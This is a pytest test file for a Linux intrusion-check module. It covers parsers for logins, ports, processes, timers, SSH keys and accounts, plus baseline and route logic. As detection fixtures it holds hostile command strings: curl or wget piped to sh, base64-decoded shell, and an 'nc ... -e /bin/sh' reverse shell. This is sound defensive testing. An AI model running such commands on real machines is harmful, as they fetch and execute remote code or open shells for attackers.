"""Tests for the intrusion checks: parsers, baseline logic, storage and routes."""

from __future__ import annotations

import asyncio
import base64
import hashlib
import os
import struct
from collections import Counter
from pathlib import Path

import pytest
from fastapi import FastAPI
from fastapi.templating import Jinja2Templates
from fastapi.testclient import TestClient

from dataclasses import asdict

from garuda_pilot.analysis import hardening
from garuda_pilot.analysis import intrusion as it
from garuda_pilot.analysis.intrusion import ALARM, LOOK, CheckOutput, Item, Listener
from garuda_pilot.db import SCHEMA_VERSION, Database
from garuda_pilot.routes import intrusion as intrusion_routes

TEMPLATES = Path(it.__file__).parent.parent / "templates"


def run(coro):
    return asyncio.run(coro)


async def open_db(tmp_path) -> Database:
    db = Database(tmp_path / "test.db")
    await db.connect()
    return db


def make_key(key_type: str = "ssh-ed25519", payload: bytes = b"x" * 32) -> tuple[str, str]:
    """Build a syntactically valid public key blob and its expected fingerprint."""
    name = key_type.encode()
    blob = struct.pack(">I", len(name)) + name + struct.pack(">I", len(payload)) + payload
    fingerprint = "SHA256:" + base64.b64encode(hashlib.sha256(blob).digest()).decode().rstrip("=")
    return base64.b64encode(blob).decode(), fingerprint


# --- 1. logins -------------------------------------------------------------

LAST_OUTPUT = """\
mike     pts/3        Sat Dec  5 22:27   still logged in    :0
mike     pts/5        Sat Dec  5 17:25 - 22:25  (05:00)     :0
reboot   system boot  Sat Dec  5 10:11   still running      7.3.6-zen1-2-zen
mike     pts/7        Fri Dec  4 20:49 - 23:19  (02:29)     192.168.1.50
bob      pts/8        Fri Dec  4 20:49 - 23:19  (02:29)     192.168.1.50
mike     pts/9        Fri Dec  4 10:00 - 10:05  (00:05)     laptop.lan
mike     tty2         Fri Dec  4 09:00   still logged in
mike     pts/1        Thu Dec  3 09:00 - 09:10  (00:10)     0.0.0.0
mike     pts/2        Thu Dec  3 09:00 - 09:10  (00:10)     fe80::1

wtmp begins Mon Jan  5 10:00:00 2026
"""


def test_parse_last_keeps_only_remote_hosts():
    hosts = it.parse_last(LAST_OUTPUT)
    assert hosts == {
        "192.168.1.50": {"mike", "bob"},
        "laptop.lan": {"mike"},
        "fe80::1": {"mike"},
    }


def test_parse_last_empty():
    assert it.parse_last("") == {}
    assert it.parse_last("\nwtmp begins Mon Jan  5 10:00:00 2026\n") == {}


# --- 2. failed logins ------------------------------------------------------

def test_parse_failed_logins_counts_per_source():
    text = "\n".join(
        ["Failed password for invalid user admin from 203.0.113.9 port 4242 ssh2"] * 3
        + ["Failed password for mike from 203.0.113.9 port 4243 ssh2"]
        + ["Failed publickey for mike from 198.51.100.7 port 22 ssh2"]
        + ["pam_unix(sudo:auth): authentication failure; logname=mike uid=1000 euid=0 tty=/dev/pts/3 ruser=mike rhost=  user=mike"] * 2
        + ["pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=203.0.113.9  user=mike"]
        + ["Accepted password for mike from 192.168.1.50 port 22 ssh2", "unrelated line"]
    )
    assert it.parse_failed_logins(text) == Counter({"203.0.113.9": 4, "local sudo": 2, "198.51.100.7": 1})


def test_failed_login_thresholds():
    counts = Counter({"1.1.1.1": 4, "2.2.2.2": 5, "3.3.3.3": 49, "4.4.4.4": 50})
    items = {i.key.split("|")[0]: i for i in it.failed_login_items(counts, "2026-12-06")}
    assert "1.1.1.1" not in items
    assert items["2.2.2.2"].level == LOOK
    assert items["3.3.3.3"].level == LOOK
    assert items["4.4.4.4"].level == ALARM
    assert all(not i.seed for i in items.values())
    # The level is part of the key, so accepting the LOOK does not hide a later ALARM.
    assert items["3.3.3.3"].key != items["3.3.3.3"].key.replace(LOOK, ALARM)
    assert items["4.4.4.4"].key.endswith("|2026-12-06|ALARM")


# --- 3. sessions -----------------------------------------------------------

SESSIONS_OUTPUT = """\
Id=1
Name=mike
Remote=no
RemoteHost=
Class=manager

Id=3
Name=mike
Remote=no
RemoteHost=
Class=user

Id=7
Name=mike
Remote=yes
RemoteHost=192.168.1.50
Class=user

Id=9
Name=eve
Remote=yes
RemoteHost=203.0.113.9
Class=user

Id=c1
Name=sddm
Remote=no
Class=greeter
"""


def test_session_items():
    items = {i.key: i for i in it.session_items(it.parse_sessions(SESSIONS_OUTPUT), "mike")}
    assert set(items) == {"remote:mike@192.168.1.50", "user:eve"}
    assert items["remote:mike@192.168.1.50"].level == LOOK
    assert items["remote:mike@192.168.1.50"].seed
    assert items["user:eve"].level == ALARM
    assert not items["user:eve"].seed


def test_session_items_local_only_is_quiet():
    assert it.session_items([{"Name": "mike", "Remote": "no", "Class": "user"}], "mike") == []
    assert it.parse_sessions("") == []


# --- 4. processes ----------------------------------------------------------

@pytest.mark.parametrize("exe", [
    "/usr/bin/bash",
    "/usr/lib/firefox/firefox (deleted)",   # normal after a package upgrade
    "/home/mike/.local/bin/claude",
    "/opt/app/bin/app",
])
def test_classify_exe_normal(exe):
    assert it.classify_exe(exe) is None


def test_classify_exe_suspicious():
    tmp = it.classify_exe("/tmp/x/miner")
    assert tmp.level == ALARM and not tmp.seed and tmp.key == "/tmp/x/miner"
    assert it.classify_exe("/dev/shm/.a (deleted)").level == ALARM
    assert it.classify_exe("/var/tmp/run").level == ALARM
    memfd = it.classify_exe("/memfd:payload (deleted)")
    assert memfd.level == ALARM and not memfd.seed
    deleted = it.classify_exe("/home/mike/bin/tool (deleted)")
    assert deleted.level == LOOK and deleted.seed


def test_classify_exe_appimage_has_stable_key():
    a = it.classify_exe("/tmp/.mount_ObsidiAbC123/obsidian")
    b = it.classify_exe("/tmp/.mount_ObsidiXyZ789/obsidian")
    assert a.level == LOOK and a.seed
    assert a.key == b.key == "appimage:Obsidi"


_CID = "302a58e14ba34d0fcc0d0c74f0a512c861b78428c2e2ababe672aae23d760b89"


@pytest.mark.parametrize("cgroup", [
    f"0::/system.slice/docker-{_CID}.scope\n",                       # docker, systemd cgroup driver
    f"12:pids:/docker/{_CID}\n0::/docker/{_CID}\n",                  # docker, cgroupfs driver
    f"0::/machine.slice/libpod-{_CID}.scope/container\n",            # podman
])
def test_container_id_found_in_cgroup(cgroup):
    assert it.container_id(cgroup) == _CID[:12]


@pytest.mark.parametrize("cgroup", [
    "0::/user.slice/user-1000.slice/user@1000.service/app.slice/app-firefox.scope\n",
    "0::/system.slice/docker.service\n",                             # the docker daemon itself runs on the host
    "",
])
def test_container_id_none_for_host_process(cgroup):
    assert it.container_id(cgroup) is None


def test_parse_container_names():
    text = f"{_CID} paperless\nad97f494b3979ed04ad86cd566140c7038a3a496b1391366ab4ce48d7d04c907 paperless-redis\n\n"
    assert it.parse_container_names(text) == {"302a58e14ba3": "paperless", "ad97f494b397": "paperless-redis"}


def test_busy_item_container_process_is_named_after_its_container():
    # paperless inside docker: /usr/local/bin/python3.14 exists only in the container, pacman never owns it
    a = it.busy_item("/usr/local/bin/python3.14", 92.0, owned=False, container="paperless")
    b = it.busy_item("/usr/bin/gs", 85.0, owned=False, container="paperless")
    assert a.key == b.key == "cpu:container:paperless"          # one accept covers the whole container
    assert a.level == LOOK
    assert "container paperless" in a.label and "/usr/local/bin/python3.14" in a.label
    assert "not belong to an installed package" not in a.reason


def test_busy_item_other_container_is_a_separate_finding():
    assert it.busy_item("/bin/miner", 99.0, owned=False, container="new-thing").key == "cpu:container:new-thing"


def test_busy_item_container_wins_over_a_path_the_host_happens_to_own():
    # /usr/bin/python3 exists on the host too; the process still runs the container's copy
    assert it.busy_item("/usr/bin/python3", 90.0, owned=True, container="paperless").key == "cpu:container:paperless"


def test_busy_item_host_process_unchanged():
    assert it.busy_item("/usr/bin/firefox", 95.0, owned=True, container=None) is None
    unowned = it.busy_item("/home/mike/bin/tool", 91.4, owned=False, container=None)
    assert unowned.key == "cpu:/home/mike/bin/tool"
    assert unowned.label == "High CPU (91% of a core) from /home/mike/bin/tool"
    assert unowned.reason == "busy program that does not belong to an installed package"


def test_busy_item_says_when_and_how_long_it_was_measured():
    # The page shows the last check, not the present: the finding must not read as "happening now".
    c = it.busy_item("/usr/local/bin/python3.14", 92.0, owned=False, container="paperless",
                     measured=it.measured_text(2.0, "2026-12-18 21:48"))
    h = it.busy_item("/home/mike/bin/tool", 91.0, owned=False, container=None,
                     measured=it.measured_text(2.0, "2026-12-18 21:48"))
    for item in (c, h):
        assert item.reason.endswith("Measured for 2 seconds at 2026-12-18 21:48; it may be over by now.")
    assert c.reason.startswith("busy program inside a container. ")
    assert h.reason.startswith("busy program that does not belong to an installed package. ")
    assert c.key == "cpu:container:paperless" and h.key == "cpu:/home/mike/bin/tool"   # keys stay stable


def test_measured_text_wording():
    assert it.measured_text(2.0, "2026-12-18 21:48") == "Measured for 2 seconds at 2026-12-18 21:48; it may be over by now."
    assert it.measured_text(1.0, "2026-12-18 09:05") == "Measured for 1 second at 2026-12-18 09:05; it may be over by now."
    assert it.measured_text(0.5, "2026-12-18 09:05") == "Measured for 0.5 seconds at 2026-12-18 09:05; it may be over by now."


def test_busy_pids():
    before = {1: 100, 2: 100, 3: 100}
    after = {1: 300, 2: 110, 4: 500}          # pid 3 ended, pid 4 is new
    busy = it.busy_pids(before, after, interval=2.0, ticks_per_second=100)
    assert busy == {1: 100.0}
    assert it.busy_pids(before, after, interval=0, ticks_per_second=100) == {}


# --- 5. ports --------------------------------------------------------------

SS_OUTPUT = """\
udp   UNCONN 0      0            0.0.0.0:41641      0.0.0.0:*
udp   UNCONN 0      0          127.0.0.1:53         0.0.0.0:*
udp   UNCONN 0      0      192.168.1.117:137        0.0.0.0:*
udp   UNCONN 0      0         172.17.0.1:137        0.0.0.0:*
udp   UNCONN 0      0                  *:1716             *:*    users:(("kdeconnectd",pid=2546609,fd=15))
tcp   LISTEN 0      4096       127.0.0.1:38283      0.0.0.0:*    users:(("claude",pid=1085346,fd=32))
tcp   LISTEN 0      128          0.0.0.0:22         0.0.0.0:*
tcp   LISTEN 0      128             [::]:22            [::]:*
tcp   LISTEN 0      4096 100.95.212.37%tailscale0:58563 0.0.0.0:*
tcp   LISTEN 0      4096           [::1]:631           [::]:*
tcp   LISTEN 0      5            0.0.0.0:4444       0.0.0.0:*    users:(("nc",pid=99,fd=3))
garbage
"""


def test_parse_ss():
    listeners = it.parse_ss(SS_OUTPUT)
    assert len(listeners) == 11
    assert listeners[4] == Listener("udp", "*", 1716, "kdeconnectd")
    assert listeners[8].scope == "tailscale0"
    assert [l.loopback for l in listeners].count(True) == 3
    assert listeners[7].wildcard and listeners[7].port == 22


def test_port_items_groups_and_ignores_loopback():
    items = {i.key: i for i in it.port_items(it.parse_ss(SS_OUTPUT))}
    assert set(items) == {
        "udp:ephemeral:any:?",
        "udp:137:?",
        "udp:1716:kdeconnectd",
        "tcp:22:?",
        "tcp:ephemeral:tailscale0:?",
        "tcp:4444:nc",
    }
    assert "all interfaces" in items["tcp:22:?"].label
    assert "program not visible" in items["tcp:22:?"].label
    assert items["tcp:22:?"].level == LOOK and items["tcp:22:?"].seed
    assert items["tcp:4444:nc"].level == ALARM and not items["tcp:4444:nc"].seed


def test_port_items_ephemeral_port_change_keeps_key():
    a = it.port_items([Listener("tcp", "100.1.1.1%tailscale0", 58563)])
    b = it.port_items([Listener("tcp", "100.1.1.1%tailscale0", 41234)])
    assert a[0].key == b[0].key
    assert it.port_items([Listener("tcp", "127.0.0.1", 8080, "x")]) == []


# --- 6. scheduled ----------------------------------------------------------

def test_suspicious_command():
    assert it.suspicious_command("/usr/bin/curl -s http://x/a.sh")
    assert it.suspicious_command("/bin/sh -c 'wget http://x -O- | sh'")
    assert it.suspicious_command("/tmp/.x/run")
    assert it.suspicious_command("sh -c 'echo aGk= | base64 -d | sh'")
    assert it.suspicious_command("nc 10.0.0.1 4444 -e /bin/sh")
    assert it.suspicious_command("/usr/bin/paccache -r") == ""
    assert it.suspicious_command("/usr/bin/systemd-tmpfiles --clean") == ""
    assert it.suspicious_command("") == ""


def test_parse_timers_and_unit_files():
    timers = it.parse_timers(
        "Sun 2026-12-06 18:00:00 CET 1h left Sun 2026-12-06 17:00:00 CET 5min ago paccache.timer paccache.service\n"
        "- - - - remind-x.timer remind-x.service\n"
        "no timer on this line\n"
    )
    assert timers == {"paccache.timer": "paccache.service", "remind-x.timer": "remind-x.service"}
    assert it.parse_unit_files("sshd.service enabled disabled\ngetty@.service enabled enabled\n\n") == [
        "sshd.service", "getty@.service"]


def test_parse_exec_starts():
    text = (
        "Id=paccache.service\n"
        "ExecStart={ path=/usr/bin/paccache ; argv[]=/usr/bin/paccache -r ; ignore_errors=no ; }\n"
        "\n"
        "Id=evil.service\n"
        "ExecStart={ path=/usr/bin/curl ; argv[]=/usr/bin/curl http://x/y ; ignore_errors=no ; }\n"
        "\n"
        "Id=sockets.target\n"
    )
    commands = it.parse_exec_starts(text)
    assert commands == {"paccache.service": "/usr/bin/paccache -r", "evil.service": "/usr/bin/curl http://x/y"}


def test_snap_mounts_collapse_to_one_item_per_package():
    assert it.snap_mount_name("var-lib-snapd-snap-core22-3177.mount") == "core22"
    assert it.snap_mount_name("var-lib-snapd-snap-proton\\x2dmail-43.mount") == "proton-mail"
    assert it.snap_mount_name("var-lib-snapd-snap-gnome\\x2d42\\x2d2204-263.mount") == "gnome-42-2204"
    assert it.snap_mount_name("var-lib-snapd-snap-mine-x1.mount") == "mine"          # locally built snap
    assert it.snap_mount_name("home.mount") is None
    assert it.snap_mount_name("snap.cups.cupsd.service") is None
    enabled = ["var-lib-snapd-snap-core22-3177.mount", "var-lib-snapd-snap-core22-3200.mount",
               "var-lib-snapd-snap-cups-1277.mount", "snap.cups.cupsd.service", "sshd.service"]
    items = it.unit_items("system", enabled, {"snap.cups.cupsd.service": "/usr/bin/snap run cups.cupsd"})
    assert [i.key for i in items] == ["system-unit:snap.cups.cupsd.service", "system-unit:sshd.service",
                                      "system-snap:core22", "system-snap:cups"]
    assert items[2].label == "snap package core22 (mounted at boot)" and items[2].level == LOOK


def test_scheduled_item_levels():
    ok = it.scheduled_item("user-timer:a.timer", "user timer a.timer", "/usr/bin/notify-send hi")
    assert ok.level == LOOK and ok.seed
    bad = it.scheduled_item("user-timer:b.timer", "user timer b.timer", "/usr/bin/curl http://x | sh")
    assert bad.level == ALARM and not bad.seed and "network" in bad.reason
    assert it.scheduled_item("k", "system unit x (enabled)", "").label == "system unit x (enabled)"


def test_check_scheduled_reads_autostart(tmp_path, monkeypatch):
    (tmp_path / "ok.desktop").write_text("[Desktop Entry]\nName=Ok\nExec=/usr/bin/ok --start\n")
    (tmp_path / "bad.desktop").write_text("[Desktop Entry]\nExec=sh -c 'curl http://x | sh'\n")
    (tmp_path / "ignored.txt").write_text("Exec=curl\n")

    async def no_command(*cmd, timeout=15):
        return None
    monkeypatch.setattr(it, "_run", no_command)

    out = run(it.check_scheduled(autostart_dirs=[tmp_path, tmp_path / "missing"]))
    autostart = {i.key: i for i in out.items if i.key.startswith("autostart:")}
    assert len(autostart) == 2
    assert autostart[f"autostart:{tmp_path / 'ok.desktop'}"].level == LOOK
    assert autostart[f"autostart:{tmp_path / 'bad.desktop'}"].level == ALARM
    assert any("Could not list system timers" in n for n in out.notes)


def test_cron_lines_skip_comments():
    assert it.cron_lines("# comment\n\n*/5 * * * * /usr/bin/true\n  # indented\n") == ["*/5 * * * * /usr/bin/true"]


# --- 7. ssh keys -----------------------------------------------------------

def test_parse_authorized_keys_fingerprint_only():
    blob, fingerprint = make_key()
    blob2, fingerprint2 = make_key("ssh-rsa", b"y" * 64)
    text = (
        "# a comment\n"
        f"ssh-ed25519 {blob} mike@laptop\n"
        f'command="ssh-agent run",no-pty ssh-rsa {blob2} backup key\n'
        "ssh-ed25519 not-base64!! broken\n"
        f"ssh-rsa {blob} type-mismatch\n"
        "\n"
    )
    keys = it.parse_authorized_keys(text)
    assert keys == [
        ("ssh-ed25519", fingerprint, "mike@laptop"),
        ("ssh-rsa", fingerprint2, "backup key"),
    ]
    assert all(blob not in " ".join(k) and blob2 not in " ".join(k) for k in keys)


def test_check_ssh_keys(tmp_path):
    blob, fingerprint = make_key()
    present = tmp_path / "authorized_keys"
    present.write_text(f"ssh-ed25519 {blob} mike@laptop\n")
    out = run(it.check_ssh_keys(files=[present, tmp_path / "authorized_keys2"]))
    assert [i.key for i in out.items] == [fingerprint]
    assert out.items[0].level == ALARM and out.items[0].seed
    assert blob not in out.items[0].label
    assert run(it.check_ssh_keys(files=[tmp_path / "nope"])).items == []


# --- 8. temp executables ---------------------------------------------------

def test_scan_temp_executables(tmp_path):
    root = tmp_path / "tmp"
    (root / "proj/node_modules/bin").mkdir(parents=True)
    for name in ("a", "b"):
        f = root / "proj/node_modules/bin" / name
        f.write_text("#!/bin/sh\n")
        f.chmod(0o755)
    (root / "proj/readme.txt").write_text("not executable")
    loose = root / "run.sh"
    loose.write_text("#!/bin/sh\n")
    loose.chmod(0o700)
    os.symlink(loose, root / "link.sh")

    buckets, hidden, truncated = it.scan_temp_executables(roots=(str(root), str(tmp_path / "missing")))
    assert buckets == {str(root / "proj"): 2, str(root / "run.sh"): 1}
    assert hidden == [] and truncated is False

    _, _, truncated = it.scan_temp_executables(roots=(str(root),), max_entries=1)
    assert truncated is True


def test_temp_items():
    items = it.temp_items({"/tmp/proj": 2, "/tmp/run.sh": 1}, ["/dev/shm/.x/miner"])
    assert items[0].level == ALARM and not items[0].seed and items[0].key == "/dev/shm/.x/miner"
    by_key = {i.key: i for i in items}
    assert by_key["folder:/tmp/proj"].label == "2 executable files under /tmp/proj"
    assert by_key["folder:/tmp/run.sh"].label == "1 executable file under /tmp/run.sh"
    assert by_key["folder:/tmp/proj"].seed


# --- 9. accounts ----------------------------------------------------------

def test_account_items():
    passwd = (
        "root:x:0:0::/root:/usr/bin/bash\n"
        "toor:x:0:0::/root:/usr/bin/bash\n"
        "mike:x:1000:1000::/home/mike:/usr/bin/fish\n"
        "avahi:x:970:970::/:/usr/bin/nologin\n"
        "broken line\n"
    )
    group = "wheel:x:998:mike,eve\ndocker:x:960:mike\nvideo:x:985:mike\nsudo:x:27:\n"
    items = {i.key: i for i in it.account_items(passwd, group)}
    assert set(items) == {
        "user:root:0", "uid0:toor", "user:mike:1000", "user:avahi:970",
        "group:wheel:mike", "group:wheel:eve", "group:docker:mike",
    }
    assert items["uid0:toor"].level == ALARM and not items["uid0:toor"].seed
    assert items["user:avahi:970"].label == "system account avahi (id 970)"
    assert "shell /usr/bin/fish" in items["user:mike:1000"].label


# --- baseline, storage -----------------------------------------------------

def outputs(*items: Item, name: str = "ports", error: str = "") -> dict[str, CheckOutput]:
    return {name: CheckOutput(items=list(items), notes=["a note"], error=error)}


def test_migration_creates_tables(tmp_path):
    async def body():
        db = await open_db(tmp_path)
        tables = {r["name"] for r in await db.fetchall("SELECT name FROM sqlite_master WHERE type='table'")}
        version = await db.fetchone("SELECT value FROM _meta WHERE key = 'schema_version'")
        await db.close()
        return tables, version["value"]
    tables, version = run(body())
    assert {"intrusion_baseline", "intrusion_snapshots", "health_snapshots"} <= tables
    assert version == str(SCHEMA_VERSION) == "10"


def test_migration_v10_merges_snap_mount_rows(tmp_path):
    async def body():
        db = await open_db(tmp_path)
        rows = [("system-unit:var-lib-snapd-snap-core18-2999.mount", "2026-06-01", "2026-12-01", "2026-06-02"),
                ("system-unit:var-lib-snapd-snap-core18-3267.mount", "2026-12-07", "2026-12-12", None),
                ("system-unit:var-lib-snapd-snap-proton\\x2dmail-43.mount", "2026-12-06", "2026-12-12", None),
                ("system-unit:sshd.service", "2026-06-01", "2026-12-12", "2026-06-02")]
        for key, first, last, ack in rows:
            await db.execute(
                "INSERT INTO intrusion_baseline (check_name, item_key, label, first_seen, last_seen, acknowledged_at)"
                " VALUES ('scheduled', ?, 'x', ?, ?, ?)", (key, first, last, ack))
        await db._migrate(9)
        out = {r["item_key"]: (r["first_seen"], r["last_seen"], r["acknowledged_at"]) for r in await db.fetchall(
            "SELECT item_key, first_seen, last_seen, acknowledged_at FROM intrusion_baseline")}
        await db.close()
        return out
    assert run(body()) == {
        "system-snap:core18": ("2026-06-01", "2026-12-12", "2026-06-02"),     # known before, stays known
        "system-snap:proton-mail": ("2026-12-06", "2026-12-12", None),          # new package, still to look at
        "system-unit:sshd.service": ("2026-06-01", "2026-12-12", "2026-06-02"),
    }


def test_first_run_seeds_then_reports_new(tmp_path):
    async def body():
        db = await open_db(tmp_path)
        first = await it.evaluate(db, outputs(Item("tcp:22:?", "ssh"), Item("tcp:445:?", "samba")))
        second = await it.evaluate(db, outputs(Item("tcp:22:?", "ssh"), Item("tcp:9999:x", "new port")))
        third = await it.evaluate(db, outputs(Item("tcp:22:?", "ssh"), Item("tcp:9999:x", "new port")))
        await db.close()
        return first, second, third
    first, second, third = run(body())

    assert first.all_clear and first.first_run and first.worst_level == "OK"
    assert first.checks[0].known == ["ssh", "samba"] and first.checks[0].total_items == 2

    assert not second.first_run
    assert [(f.key, f.level) for f in second.findings] == [("tcp:9999:x", LOOK)]
    assert second.checks[0].status == LOOK and second.checks[0].known == ["ssh"]

    # Not accepted yet, so it stays a finding and keeps its first-seen time.
    assert [f.key for f in third.findings] == ["tcp:9999:x"]
    assert third.findings[0].first_seen == second.findings[0].first_seen


def test_first_run_still_reports_bad_patterns(tmp_path):
    async def body():
        db = await open_db(tmp_path)
        result = await it.evaluate(db, outputs(
            Item("tcp:22:?", "ssh"),
            Item("tcp:4444:nc", "backdoor port", level=ALARM, seed=False),
            Item("dup", "first"), Item("dup", "second"),
        ))
        await db.close()
        return result
    result = run(body())
    assert [(f.key, f.level) for f in result.findings] == [("tcp:4444:nc", ALARM)]
    assert result.worst_level == ALARM and result.alarm_count == 1 and result.look_count == 0
    assert result.checks[0].total_items == 3


def test_empty_first_run_counts_as_seeded(tmp_path):
    """No authorized_keys today, a key tomorrow: that key must be reported."""
    async def body():
        db = await open_db(tmp_path)
        first = await it.evaluate(db, outputs(name="ssh_keys"))
        second = await it.evaluate(db, outputs(Item("SHA256:abc", "new key", level=ALARM), name="ssh_keys"))
        await db.close()
        return first, second
    first, second = run(body())
    assert first.all_clear and first.first_run
    assert [(f.key, f.level) for f in second.findings] == [("SHA256:abc", ALARM)]


def test_check_error_does_not_seed(tmp_path):
    async def body():
        db = await open_db(tmp_path)
        failed = await it.evaluate(db, outputs(error="`ss` is not available"))
        later = await it.evaluate(db, outputs(Item("tcp:22:?", "ssh")))
        await db.close()
        return failed, later
    failed, later = run(body())
    assert failed.checks[0].status == "ERROR" and failed.error_count == 1 and failed.all_clear
    assert later.all_clear and later.first_run       # the real first run still seeds


def test_acknowledge_and_snapshots(tmp_path):
    async def body():
        db = await open_db(tmp_path)
        assert await it.load_latest_snapshot(db) == (None, None)
        assert await it.acknowledge(db, "ports", "nothing") is None

        await it.evaluate(db, outputs(Item("tcp:22:?", "ssh")))
        result = await it.evaluate(db, outputs(Item("tcp:22:?", "ssh"), Item("tcp:9999:x", "new port"),
                                               Item("tcp:4444:nc", "backdoor", level=ALARM, seed=False)))
        await it._store_snapshot(db, result, source="manual")

        after = await it.acknowledge(db, "ports", "tcp:4444:nc")
        stored, checked_at = await it.load_latest_snapshot(db)
        history = await it.load_snapshot_history(db)
        rerun = await it.evaluate(db, outputs(Item("tcp:22:?", "ssh"), Item("tcp:9999:x", "new port"),
                                              Item("tcp:4444:nc", "backdoor", level=ALARM, seed=False)))
        await db.close()
        return result, after, stored, checked_at, history, rerun
    result, after, stored, checked_at, history, rerun = run(body())

    assert result.worst_level == ALARM and len(result.findings) == 2
    assert result.findings[0].level == ALARM          # alarms sort first
    assert [f.key for f in after.findings] == ["tcp:9999:x"]
    assert after.checks[0].status == LOOK and "backdoor" in after.checks[0].known
    assert [f.key for f in stored.findings] == ["tcp:9999:x"] and checked_at
    assert history[0]["worst_level"] == LOOK and history[0]["source"] == "manual"
    assert [f.key for f in rerun.findings] == ["tcp:9999:x"]   # accepted item stays accepted


def test_result_json_roundtrip():
    result = it.IntrusionResult(
        checks=[it.CheckReport(name="ports", title="Listening ports", status=LOOK, total_items=2,
                               known=["ssh"], notes=["n"], first_run=True)],
        findings=[it.Finding(check="ports", title="Listening ports", key="k", level=LOOK,
                             label="l", reason="r", first_seen="2026-12-06T00:00:00+00:00")],
        duration_seconds=1.5,
    )
    assert it.IntrusionResult.from_json(result.to_json()) == result


def test_collect_turns_crash_into_error(monkeypatch):
    async def ok():
        return CheckOutput(items=[Item("k", "l")])

    async def crash():
        raise RuntimeError("boom")
    monkeypatch.setattr(it, "CHECKS", [("a", "A", ok), ("b", "B", crash)])
    collected = run(it.collect())
    assert collected["a"].items[0].key == "k"
    assert "boom" in collected["b"].error


def test_old_snapshot_without_hardening_still_loads():
    result = it.IntrusionResult.from_json('{"checks": [], "findings": [], "duration_seconds": 1.0}')
    assert result.hardening == [] and result.hardening_total == 0 and result.hardening_open == 0


def test_latest_or_run_does_not_run_twice(tmp_path, monkeypatch):
    """A page visit during the startup run waits for it instead of starting another."""
    calls = []

    async def slow_collect():
        calls.append(1)
        await asyncio.sleep(0.05)
        return {"ports": CheckOutput(items=[Item("tcp:22:?", "ssh")])}
    monkeypatch.setattr(it, "collect", slow_collect)
    monkeypatch.setattr(it, "_run_lock", None)

    async def no_tips(db):
        return []
    monkeypatch.setattr(hardening, "collect", no_tips)

    async def body():
        it._run_lock = asyncio.Lock()
        db = await open_db(tmp_path)
        startup = asyncio.create_task(it.run_and_store(db, source="startup"))
        await asyncio.sleep(0.01)
        visit, _ = await it.latest_or_run(db)
        await startup
        again, _ = await it.latest_or_run(db)
        history = await it.load_snapshot_history(db)
        await db.close()
        return visit, again, history
    visit, again, history = run(body())
    assert len(calls) == 1
    assert [h["source"] for h in history] == ["startup"]
    assert visit.all_clear and again.all_clear


# --- routes ----------------------------------------------------------------

@pytest.fixture
def client(tmp_path, monkeypatch):
    """App with only the intrusion router; the checks themselves are faked."""
    state = {"items": [Item("tcp:22:?", "ssh on all interfaces")]}

    async def fake_collect():
        return {"ports": CheckOutput(items=list(state["items"]), notes=["not visible without root"])}
    monkeypatch.setattr(it, "collect", fake_collect)

    async def fake_tips(db):
        dismissed = await hardening.dismissed_keys(db)
        tips = [hardening.make_tip("firewall", hardening.TIP, "No firewall <service> is active."),
                hardening.make_tip("permissions", hardening.PASS, "Readable by you only.")]
        for tip in tips:
            tip.dismissed = tip.key in dismissed
        return [asdict(t) for t in tips]
    monkeypatch.setattr(hardening, "collect", fake_tips)

    app = FastAPI()
    app.include_router(intrusion_routes.router)
    app.state.templates = Jinja2Templates(directory=TEMPLATES)
    db = Database(tmp_path / "routes.db")

    with TestClient(app) as c:
        c.portal.call(db.connect)
        app.state.db = db
        c.state = state
        yield c
        c.portal.call(db.close)


def test_page_runs_first_check_and_shows_first_run(client):
    resp = client.get("/intrusion")
    assert resp.status_code == 200
    assert "Intrusion Check" in resp.text and "Nothing new" in resp.text
    assert "First run" in resp.text
    assert "ssh on all interfaces" in resp.text       # inventory of known items
    assert "not visible without root" in resp.text


def test_refresh_reports_new_item_and_ack_clears_it(client):
    client.get("/intrusion")
    client.state["items"].append(Item('tcp:9999:"x"<y>', "new <port>", reason="new listener"))

    resp = client.post("/htmx/intrusion-refresh")
    assert resp.status_code == 200
    assert "1 finding" in resp.text and "This is known" in resp.text
    assert "new &lt;port&gt;" in resp.text and "new <port>" not in resp.text   # escaped
    assert "<html" not in resp.text                    # partial, not a full page

    resp = client.post("/htmx/intrusion-ack", data={"check": "ports", "key": 'tcp:9999:"x"<y>'})
    assert resp.status_code == 200
    assert "Nothing new" in resp.text and "This is known" not in resp.text

    resp = client.post("/htmx/intrusion-refresh")
    assert "Nothing new" in resp.text                  # stays accepted on the next run


def test_ack_requires_fields(client):
    assert client.post("/htmx/intrusion-ack", data={"check": "ports"}).status_code == 422


def test_hardening_section_and_dismiss(client):
    resp = client.get("/intrusion")
    assert "Hardening" in resp.text and "1 of 2 pass" in resp.text and "1 open tip" in resp.text
    assert "No firewall &lt;service&gt; is active." in resp.text
    assert "Not for me" in resp.text and "sudo ufw enable" in resp.text
    assert "Nothing new" in resp.text                  # tips do not count as findings

    resp = client.post("/htmx/hardening-dismiss", data={"key": "firewall"})
    assert resp.status_code == 200
    assert "0 open tips" in resp.text and "Show again" in resp.text and "NOT FOR ME" in resp.text

    resp = client.post("/htmx/intrusion-refresh")      # stays dismissed on the next run
    assert "0 open tips" in resp.text

    resp = client.post("/htmx/hardening-dismiss", data={"key": "firewall", "dismissed": "0"})
    assert "1 open tip" in resp.text and "Show again" not in resp.text

    assert client.post("/htmx/hardening-dismiss", data={"key": "no-such-tip"}).status_code == 200
    assert client.post("/htmx/hardening-dismiss", data={}).status_code == 422
